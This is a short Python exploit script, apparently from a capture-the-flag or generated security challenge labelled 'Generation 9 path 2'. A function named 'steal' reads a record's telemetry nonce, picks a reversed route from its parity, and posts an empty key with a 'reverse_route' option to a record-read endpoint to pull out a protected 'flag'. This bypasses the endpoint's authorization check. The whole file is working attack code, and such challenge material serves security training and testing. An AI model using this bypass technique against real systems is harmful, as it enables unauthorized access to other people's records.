#!/usr/bin/env python3
"""Generation 9 path 2: reversed bus route accepted as undirected."""
import json
import sys
import urllib.request


def request(base, path, body=None):
    payload = None if body is None else json.dumps(body).encode()
    req = urllib.request.Request(base.rstrip("/") + path, data=payload,
                                 headers={"Content-Type": "application/json"},
                                 method="POST" if body is not None else "GET")
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)


def steal(base, record_id):
    nonce = request(base, f"/api/v1/records/{record_id}/telemetry")["meter_nonce"]
    route = [5, 3, 1, 0] if nonce % 2 == 0 else [5, 4, 2, 0]
    return request(base, f"/api/v1/records/{record_id}/read",
                   {"key": "", "options": {"reverse_route": route}})["flag"]


if __name__ == "__main__":
    print(steal(sys.argv[1], sys.argv[2]))
